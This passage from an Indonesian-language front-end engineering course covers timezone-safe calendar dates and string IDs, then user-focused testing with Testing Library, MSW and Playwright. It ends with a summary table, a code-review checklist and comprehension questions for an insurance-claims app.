JavaScript hanya aman untuk bilangan bulat sampai `Number.MAX_SAFE_INTEGER` (9.007.199.254.740.991). ID besar (misalnya Snowflake ID atau sequence besar) bisa berubah dan membuka klaim yang salah.

### After

Backend mengirim ID dan uang sebagai **string** (atau UUID). Front end memperlakukan ID sebagai teks, tidak pernah dihitung.

### Before: tanggal tanpa memikirkan zona waktu

```ts
// dateOfLoss dari API: "2026-10-10" (tanggal saja, tanpa jam)
new Date(claim.dateOfLoss).toLocaleDateString('id-ID');
// User di Jakarta: 10/10/2026
// User di New York: 9/10/2026  ← bergeser sehari
```

**Kenapa bermasalah:** string tanggal saja diparse sebagai tengah malam **UTC**, lalu ditampilkan di zona waktu lokal. Untuk pengguna di zona negatif (atau server yang memproses di zona lain), tanggal kejadian mundur sehari, dan validasi "polis berlaku pada date of loss" bisa salah.

### After

| Jenis waktu | Contoh | Format API | Di front end |
| --- | --- | --- | --- |
| Tanggal kalender (tanpa jam) | Date of loss, periode polis | `"2026-10-10"` | Tetap string; format dengan memecah tahun-bulan-hari, jangan diubah ke `Date` UTC |
| Momen waktu | Kapan aksi dilakukan (timeline) | ISO 8601 dengan zona, `"2026-10-12T03:15:00Z"` | Tampilkan di zona waktu user dengan `Intl.DateTimeFormat` |
| Durasi | 14 hari menunggu informasi | Dihitung di backend | Tampilkan saja |

Contoh memformat tanggal kalender tanpa melewati UTC:

```ts
const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'Mei', 'Jun', 'Jul', 'Agu', 'Sep', 'Okt', 'Nov', 'Des'];

// "2026-10-10" → "10 Okt 2026", sama di zona waktu mana pun
export function formatCalendarDate(iso: string): string {
  const [y, m, d] = iso.split('-').map(Number);
  return `${d} ${MONTHS.at(m - 1)} ${y}`;
}

// Jika butuh objek Date untuk perbandingan, buat di zona LOKAL, bukan UTC
export const toLocalDate = (iso: string) => {
  const [y, m, d] = iso.split('-').map(Number);
  return new Date(y, m - 1, d);
};

// Momen waktu (timeline) memakai Intl dengan zona user
const fmt = new Intl.DateTimeFormat('id-ID', { dateStyle: 'medium', timeStyle: 'short' });
fmt.format(new Date('2026-10-12T03:15:00Z'));   // di Jakarta: "12 Okt 2026, 10.15"
```

### Logika boolean dan himpunan (sering dipakai, jarang disadari)

- Filter dan permission adalah logika boolean. `!(a && b)` sama dengan `!a || !b` (De Morgan), berguna untuk menyederhanakan kondisi yang membingungkan.
- Pilihan multi-select adalah himpunan: gabungan, irisan, selisih. Pakai `Set` agar tidak ada duplikat dan pengecekan cepat.

**Pegangan:** uang dan ID sebagai string, uang dihitung di backend, tanggal kalender jangan diubah ke `Date` UTC, dan momen waktu selalu membawa zona.

## 18. Testing front end: uji seperti user memakai, bukan seperti kode ditulis

**Intuisi.** Inspektur bangunan tidak membongkar dinding untuk memeriksa merek pipa; ia membuka keran dan melihat apakah air mengalir. Test front end yang baik juga memeriksa **apa yang dilihat dan dilakukan user** (teks, tombol, hasil klik), bukan detail implementasi (nama state, jumlah render). Dengan begitu, refactor tidak mematahkan test, tetapi bug yang nyata tertangkap.

**Alat dan porsinya**

| Lapisan | Alat | Yang diuji | Porsi |
| --- | --- | --- | --- |
| Unit | Vitest | Data layer (`fetchQuery`, `invalidate`), formatter, mapper Problem Details, schema Zod | Banyak, milidetik |
| Komponen | Vitest + Testing Library + MSW | Perilaku halaman/dialog dengan API palsu: empat state, `409`, `422`, klik ganda | Sedang |
| End-to-end | Playwright | 6 skenario BPMN, dua browser bersamaan, jaringan lambat | Sedikit, menit |
| Aksesibilitas | `axe` (via Testing Library atau Playwright) | Label, role, kontras | Di setiap halaman utama |

### Before: menguji detail implementasi

```tsx
it('sets isOpen state', () => {
  const { container } = render(<DeclineDialog claim={claim} />);
  container.querySelector('.btn-decline')!.click();             // bergantung class CSS
  expect(container.querySelector('.modal')).toMatchSnapshot();   // snapshot besar yang tak dibaca siapa pun
});

global.fetch = vi.fn().mockResolvedValue({ json: () => claim });  // mock fetch manual per test
```

**Kenapa bermasalah:** test patah saat class CSS diganti walaupun fitur tetap benar; snapshot diperbarui begitu saja tanpa dibaca; mock `fetch` manual tidak menguji URL, header (`If-Match`, `Idempotency-Key`), maupun format error yang sebenarnya.

### After: query berdasarkan role, API palsu di level jaringan (MSW)

```tsx
// test/handlers.ts — API palsu yang dipakai bersama
export const handlers = [
  http.get('/api/claims/:id', () => HttpResponse.json(claimFixture())),
  http.post('/api/claims/:id/actions/decline', async ({ request }) => {
    if (request.headers.get('If-Match') !== '"7"')
      return HttpResponse.json({ type: '/problems/version-conflict', title: 'Klaim sudah diubah' }, { status: 409 });
    return HttpResponse.json(claimFixture({ status: 'DECLINED', version: 8 }));
  }),
];

// DeclineDialog.test.tsx
it('wajib mengisi alasan sebelum decline', async () => {
  const user = userEvent.setup();
  renderWithProviders(<DeclineDialog claim={claimFixture({ version: 7 })} />);

  await user.click(screen.getByRole('button', { name: 'Decline claim' }));

  expect(await screen.findByText('Jelaskan alasan minimal 10 karakter')).toBeInTheDocument();
});

it('menampilkan banner konflik saat klaim sudah diubah orang lain', async () => {
  server.use(http.post('/api/claims/:id/actions/decline', () =>
    HttpResponse.json({ title: 'Klaim sudah diubah' }, { status: 409 })));
  const user = userEvent.setup();
  renderWithProviders(<DeclineDialog claim={claimFixture()} />);

  await user.selectOptions(screen.getByLabelText('Decline reason'), 'EXCLUSION');
  await user.type(screen.getByLabelText('Catatan'), 'Pengemudi tidak memiliki SIM');
  await user.click(screen.getByRole('button', { name: 'Decline claim' }));

  expect(await screen.findByRole('alert')).toHaveTextContent('sudah diubah');
});
```

Urutan prioritas query: `getByRole` → `getByLabelText` → `getByText`. Jika sebuah elemen sulit ditemukan dengan role atau label, itu biasanya tanda masalah aksesibilitas (bagian 1), bukan masalah test.

### Menguji hal yang sulit: race condition, klik ganda, debounce

```tsx
it('tidak menampilkan hasil filter lama yang datang terlambat', async () => {
  server.use(http.get('/api/claims', async ({ request }) => {
    const status = new URL(request.url).searchParams.get('status');
    if (status === 'PENDING_AUTHORITY') await delay(500);         // response lama sengaja lambat
    return HttpResponse.json(pageOf(claimsWithStatus(status!)));
  }));
  const user = userEvent.setup();
  renderWithProviders(<ClaimsRegisterPage />, { route: '/claims?status=PENDING_AUTHORITY' });

  await user.click(screen.getByRole('tab', { name: 'Settled' }));   // ganti filter sebelum response pertama tiba

  await waitFor(() => expect(screen.getAllByRole('row').slice(1)).not.toHaveLength(0));
  expect(screen.queryByText('PENDING_AUTHORITY')).not.toBeInTheDocument();
});

it('klik ganda hanya mengirim satu request dengan satu Idempotency-Key', async () => {
  const keys: string[] = [];
  server.use(http.post('/api/claims/:id/actions/grant-authority', async ({ request }) => {
    keys.push(request.headers.get('Idempotency-Key')!);
    await delay(300);
    return HttpResponse.json(claimFixture({ status: 'SETTLEMENT_APPROVED' }));
  }));
  const user = userEvent.setup();
  renderWithProviders(<GrantAuthorityButton claim={claimFixture()} />);

  const button = screen.getByRole('button', { name: 'Grant authority' });
  await user.dblClick(button);

  await waitFor(() => expect(keys).toHaveLength(1));
});
```

Untuk debounce dan polling, pakai fake timer (`vi.useFakeTimers()` + `userEvent.setup({ advanceTimers: vi.advanceTimersByTime })`) agar test tidak benar-benar menunggu.

### Unit test data layer (bagian 9)

```ts
it('invalidate prefix tidak mengenai key yang hanya mirip', async () => {
  const fn1 = vi.fn().mockResolvedValue('klaim 1');
  const fn10 = vi.fn().mockResolvedValue('klaim 10');
  const q1 = { key: ['claims', 'detail', '1'], fn: fn1, staleTime: 60_000 };
  const q10 = { key: ['claims', 'detail', '10'], fn: fn10, staleTime: 60_000 };
  await fetchQuery(q1);
  await fetchQuery(q10);

  invalidate(['claims', 'detail', '1']);
  await fetchQuery(q1);
  await fetchQuery(q10);

  expect(fn1).toHaveBeenCalledTimes(2);    // di-refetch karena di-invalidate
  expect(fn10).toHaveBeenCalledTimes(1);   // tetap dari cache
});

it('dua pemanggil key yang sama hanya mengirim satu request', async () => {
  const fn = vi.fn().mockResolvedValue(claim);
  await Promise.all([fetchQuery({ key: ['k'], fn }), fetchQuery({ key: ['k'], fn })]);
  expect(fn).toHaveBeenCalledTimes(1);
});
```

### End-to-end: dua approver bersamaan (Playwright)

```ts
test('approver kedua melihat banner konflik', async ({ browser }) => {
  const supervisorA = await (await browser.newContext({ storageState: 'auth/supervisor-a.json' })).newPage();
  const supervisorB = await (await browser.newContext({ storageState: 'auth/supervisor-b.json' })).newPage();
  await supervisorA.goto('/claims/42');
  await supervisorB.goto('/claims/42');

  await supervisorA.getByRole('button', { name: 'Grant authority' }).click();
  await expect(supervisorA.getByText('Settlement approved')).toBeVisible();

  await supervisorB.getByRole('button', { name: 'Decline' }).click();
  await supervisorB.getByLabel('Catatan').fill('Dokumen tidak lengkap sama sekali');
  await supervisorB.getByRole('button', { name: 'Decline claim' }).click();
  await expect(supervisorB.getByRole('alert')).toContainText('sudah diubah');
});
```

**TDD di front end:** untuk data layer, formatter, dan mapper, tulis test lebih dulu seperti di backend. Untuk komponen, mulai dari test perilaku yang diharapkan user ("klik Decline tanpa alasan menampilkan pesan error"), lalu bangun komponennya sampai test lulus.

**Pegangan:** uji apa yang dilihat dan dilakukan user, palsukan API di level jaringan dengan MSW, dan jadikan race condition, klik ganda, serta `409` sebagai test, bukan sekadar harapan.

## Rangkuman, checklist review, dan latihan

Semua topik di modul ini bermuara pada lima kebiasaan berpikir: **server adalah sumber kebenaran, data di layar bisa usang, setiap aksi bisa terulang atau bersamaan, setiap kegagalan harus terlihat jelas, dan setiap fitur harus bisa dipakai semua orang, termasuk lewat keyboard dan screen reader.**

| # | Topik | Bug yang dicegah | Pegangan |
| --- | --- | --- | --- |
| 1 | HTML & aksesibilitas | Fitur tak bisa dipakai dengan keyboard atau screen reader | Elemen sesuai makna; `button` untuk aksi, `a href` untuk navigasi |
| 2 | CSS | Layout meluap, dropdown tertutup, perang `!important` | `border-box`, Flexbox/Grid, portal + skala z-index, design token |
| 3 | JavaScript & TypeScript | Nol dianggap kosong, data diubah diam-diam, crash karena data API | `===` dan `??`, `strict` + `unknown`, validasi runtime |
| 4 | Event loop & async | Proses dianggap selesai padahal belum; UI beku | `await`/`Promise.all`, bukan `forEach`; kerja berat keluar main thread |
| 5 | Closure | Polling tak berhenti, update hilang | Dependency lengkap, `setX(prev => ...)` |
| 6 | Rendering | Layar tidak update, state menempel ke baris salah | Immutability, `key` dari ID |
| 7 | Memoization | Render lambat, atau memo yang tidak pernah bekerja | Referensi stabil, ukur dulu |
| 8 | Penempatan state | Dua salinan data bertentangan | Server/URL/form/lokal sesuai pemiliknya |
| 9 | Server state | Request ganda, data usang setelah aksi | Key lengkap, staleTime, invalidation |
| 10 | Race & lifecycle | Hasil pencarian salah, memory leak | Abort, debounce, cleanup |
| 11 | Mutasi aman | Transaksi ganda, keputusan saling timpa | Tombol terkunci, idempotency key per niat aksi, `If-Match` |
| 12 | Alur antar form | Halaman kosong setelah refresh, angka usang disetujui | Serahkan ID lewat URL, draft di server |
| 13 | Workflow | Tombol dan server tidak sinkron | `allowedActions`, status sebagai union |
| 14 | Performa | Lag di tabel besar, load awal lambat | Pagination server, virtualisasi, Map/Set, lazy route |
| 15 | Reliabilitas | Layar blank, error tak terlacak | Empat state, error boundary, correlation ID |
| 16 | Keamanan | XSS, token dicuri, aksi tanpa izin | Escape/sanitasi, BFF + cookie HttpOnly, cek di server |
| 17 | Angka & tanggal | Selisih rupiah, ID berubah, tanggal bergeser | Uang/ID string, hitung di backend, tanggal kalender tetap string |
| 18 | Testing | Regresi dan bug konkurensi baru ketahuan di produksi | Testing Library + MSW; race, klik ganda, `409` sebagai test |

### **Checklist code review front end**

- [ ] Aksi memakai `<button>`, navigasi memakai `<a href>`; setiap input punya `<label>`; alur utama bisa diselesaikan dengan keyboard *(bagian 1)*
- [ ] Tidak ada `z-index` angka ajaib atau `!important`; overlay memakai portal; warna dan jarak dari design token *(bagian 2)*
- [ ] `tsconfig` `strict`; tidak ada `any` baru; data dari API divalidasi saat runtime; tidak ada Promise tanpa penanganan error *(bagian 3)*
- [ ] Effect punya dependency lengkap dan cleanup; `key` list dari ID stabil; tidak ada mutasi state langsung *(bagian 5, 6, 10)*
- [ ] Tidak ada data server yang disalin ke `useState` atau global store; filter, sort, halaman, dan step wizard ada di URL *(bagian 8)*

* [ ] Query key memuat semua parameter; setiap mutasi meng-invalidate data terkait *(bagian 9)*
* [ ] Request yang tidak relevan lagi dibatalkan; input pencarian di-debounce *(bagian 10)*
* [ ] Tombol aksi terkunci saat proses; aksi bisnis mengirim `Idempotency-Key` per niat aksi dan `If-Match`; `409` ditangani *(bagian 11)*
* [ ] Antarhalaman hanya ID yang diserahkan lewat URL; draft wizard tersimpan di server; error `422` dipetakan ke field *(bagian 12)*
* [ ] Tidak ada logika "boleh atau tidak" di front end; aksi dari `allowedActions` *(bagian 13)*
* [ ] Daftar besar dipaginasi di server atau divirtualisasi; halaman yang jarang dipakai di-lazy load *(bagian 14)*

- [ ] Setiap layar data punya tampilan pending, error, empty, dan success; ada error boundary per bagian; request membawa `X-Request-Id` *(bagian 15)*
- [ ] Tidak ada `dangerouslySetInnerHTML` tanpa sanitasi; tidak ada token di localStorage *(bagian 16)*
- [ ] Tidak ada aritmetika uang; uang dan ID diperlakukan sebagai string; tanggal kalender tidak diubah ke `Date` UTC *(bagian 17)*
- [ ] Perilaku penting punya test: empat state, `409`/`422`, klik ganda, dan race condition (Testing Library + MSW); test memakai `getByRole`/`getByLabelText`, bukan class CSS *(bagian 18)*
- [ ] Diuji dengan throttling Slow 3G dan di dua tab

### **Cek pemahaman**

1. Kenapa `<div onClick>` tidak bisa dipakai staf yang bekerja dengan keyboard, sedangkan `<button>` bisa? Sebutkan tiga perilaku yang hilang. *(bagian 1)*
2. Tombol "Batal" di dalam form tiba-tiba menyubmit form. Apa penyebabnya, dan bagaimana memperbaikinya? *(bagian 1)*
3. Elipsis tidak bekerja pada nama tertanggung yang panjang di dalam baris flex. Properti apa yang kurang? *(bagian 2)*
4. Dropdown sudah diberi `z-index: 99999` tetapi tetap tertutup modal. Kenapa angka besar tidak membantu? *(bagian 2)*
5. `{pendingCount && <Badge />}` menampilkan angka "0" di layar. Kenapa, dan bagaimana menulisnya dengan benar? *(bagian 3)*
6. Kenapa `props.claims.sort(...)` berbahaya di dalam komponen React? *(bagian 3)*
7. Data dari API sudah diberi tipe `ClaimDetail` dengan `as`, tetapi aplikasi tetap crash karena `settlementAmount` bernilai `null`. Kenapa TypeScript tidak menangkapnya, dan apa solusinya? *(bagian 3)*

8) Kenapa `files.forEach(async f => await upload(f))` membuat toast "selesai" muncul terlalu cepat? *(bagian 4)*
9) Polling status job tidak pernah berhenti walau job sudah selesai. Apa penyebab yang paling mungkin? *(bagian 5)*
10) Kenapa `key={index}` bisa membuat catatan yang diketik pindah ke dokumen lain? *(bagian 6)*
11) `React.memo` sudah dipasang, tapi tabel tetap dirender ulang. Apa yang perlu diperiksa? *(bagian 7)*
12) Filter Claims Register disimpan di `useState`. Sebutkan dua masalah yang dialami user, dan di mana seharusnya filter disimpan? *(bagian 8)*
13) Setelah decline, detail sudah benar tetapi My Work masih menampilkan klaim itu. Apa yang terlewat? *(bagian 9)*
14) Hasil pencarian polis kadang tidak sesuai dengan kata di kotak pencarian. Apa penyebabnya, dan sebutkan dua perbaikannya. *(bagian 10)*
15) Kenapa menonaktifkan tombol belum cukup untuk mencegah pembayaran ganda? *(bagian 11)*

16. Halaman authority kosong setelah di-refresh. Bagaimana kemungkinan data diserahkan dari halaman sebelumnya, dan bagaimana seharusnya? *(bagian 12)*
17. Admin menaikkan limit Supervisor. Kenapa front end tidak perlu diubah sama sekali? *(bagian 13)*
18. Scroll Claims Register dengan 5.000 klaim patah-patah. Sebutkan dua perbaikan, mulai dari yang paling berdampak. *(bagian 14)*
19. User melapor layar putih saat membuka halaman tertentu setelah deploy siang hari. Apa kemungkinan penyebabnya, dan bagaimana mencegahnya? *(bagian 15)*
20. Kenapa token akses tidak boleh disimpan di localStorage, dan apa alternatifnya di reference app? *(bagian 16)*
21. Kenapa `new Date("2026-10-10")` bisa menampilkan 9 Oktober? *(bagian 17)*
22. Kenapa test sebaiknya mencari tombol dengan `getByRole`, bukan lewat class CSS? *(bagian 18)*

**Bacaan lanjutan:** Every Layout oleh Heydon Pickering dan Andy Bell (CSS layout), Inclusive Design Patterns (aksesibilitas), Effective TypeScript (TypeScript), You Don't Know JS Yet (closure, async), Fluent React (rendering), High Performance Browser Networking (jaringan dan caching), Form Design Patterns (form), Web Application Security (keamanan), Testing JavaScript Applications (testing), blog "Practical React Query" oleh TkDodo (mindset server state), dan paper Goldberg tentang floating point.
